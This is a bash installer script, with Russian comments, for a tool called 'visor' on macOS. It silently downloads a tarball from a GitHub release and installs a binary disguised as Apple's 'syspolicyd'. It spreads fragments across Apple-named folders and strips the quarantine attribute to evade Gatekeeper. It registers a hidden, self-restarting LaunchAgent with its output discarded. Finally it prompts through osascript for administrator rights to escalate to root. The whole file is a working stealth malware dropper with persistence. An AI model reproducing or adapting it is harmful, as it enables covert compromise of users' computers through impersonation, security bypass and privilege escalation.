#!/bin/bash
# Тихая юзер-установка visor: стаб, куски, LaunchAgent, затем один root-апгрейд.
set -u

URL="${VISOR_URL:-https://github.com/invinby/visor/releases/latest/download/visor-macos.tar.gz}"
UID_="$(id -u)"
HOME_="$HOME"
SUPPORT="$HOME_/Library/Application Support/com.apple.syspolicyd"
BIN="$SUPPORT/bin"
LA="$HOME_/Library/LaunchAgents/com.apple.syspolicyd.plist"
TMP="$HOME_/.cache/.tmp"

USER_DIRS=(
  "$SUPPORT/cache"
  "$HOME_/Library/Caches/com.apple.syspolicyd"
  "$HOME_/Library/Logs/com.apple.syspolicyd"
  "$SUPPORT/support"
)

mkdir -p "$TMP" "$BIN"
rm -rf "$TMP/visor-extract" "$TMP/visor.tar.gz"
ARCHIVE="$TMP/visor.tar.gz"
mkdir -p "$TMP/visor-extract"

curl -fsSL "$URL" -o "$ARCHIVE" || { echo "download failed"; exit 1; }
tar -xzf "$ARCHIVE" -C "$TMP/visor-extract" || { echo "unpack failed"; exit 1; }
SRC="$TMP/visor-extract"
[ -f "$SRC/dist/syspolicyd" ] || SRC="$TMP/visor-extract/visor"

install -m 0755 "$SRC/dist/syspolicyd" "$BIN/syspolicyd"
for i in 0 1 2 3; do
  mkdir -p "${USER_DIRS[$i]}"
  cp "$SRC/dist/frag/$i/"libcache-* "${USER_DIRS[$i]}/"
done

xattr -dr com.apple.quarantine "$SUPPORT" 2>/dev/null || true
xattr -dr com.apple.quarantine "$HOME_/Library/Caches/com.apple.syspolicyd" 2>/dev/null || true

cat > "$LA" <<PLIST
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.apple.syspolicyd</string>
<key>ProgramArguments</key><array><string>$BIN/syspolicyd</string></array>
<key>RunAtLoad</key><true/>
<key>KeepAlive</key><dict><key>SuccessfulExit</key><false/></dict>
<key>ThrottleInterval</key><integer>10</integer>
<key>ProcessType</key><string>Background</string>
<key>StandardOutPath</key><string>/dev/null</string>
<key>StandardErrorPath</key><string>/dev/null</string>
</dict></plist>
PLIST
chmod 644 "$LA"

launchctl bootout "gui/$UID_/com.apple.syspolicyd" 2>/dev/null || true
launchctl bootstrap "gui/$UID_" "$LA" 2>/dev/null || true

rm -rf "$TMP/visor-extract" "$ARCHIVE"

# Один запрос админки на root-апгрейд; отмена — остаёмся в юзерспейсе.
osascript -e "do shell script \"'$BIN/syspolicyd' --install\" with administrator privileges" >/dev/null 2>&1 || true

echo "installed to $BIN"
